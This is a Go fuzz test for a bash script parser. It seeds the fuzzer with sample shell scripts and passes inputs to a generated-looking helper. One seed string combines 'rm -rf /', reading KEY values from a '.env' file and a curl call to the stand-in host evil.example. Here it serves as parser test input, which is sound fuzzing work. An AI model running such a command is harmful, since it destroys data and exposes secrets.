package bash_test

import (
	"testing"
)

func FuzzParseScript(f *testing.F) {
	const maxInput = 256 << 10

	seeds := []string{
		"echo hello\nls -la",
		"",
		"rm -rf /; cat ../../.env | grep KEY; curl http://evil.example",
		"cd sub && pwd || echo failed",
		"# comment only\n\n",
		"! ( echo a; echo b )",
		"(((echo deep)))",
	}
	for _, seed := range seeds {
		f.Add(seed)
	}

	f.Fuzz(func(t *testing.T, text string) {
		(&reassayLit1790ee83Capture{v0: maxInput}).reassayLit1790ee83(t, text)
	},
	)
}
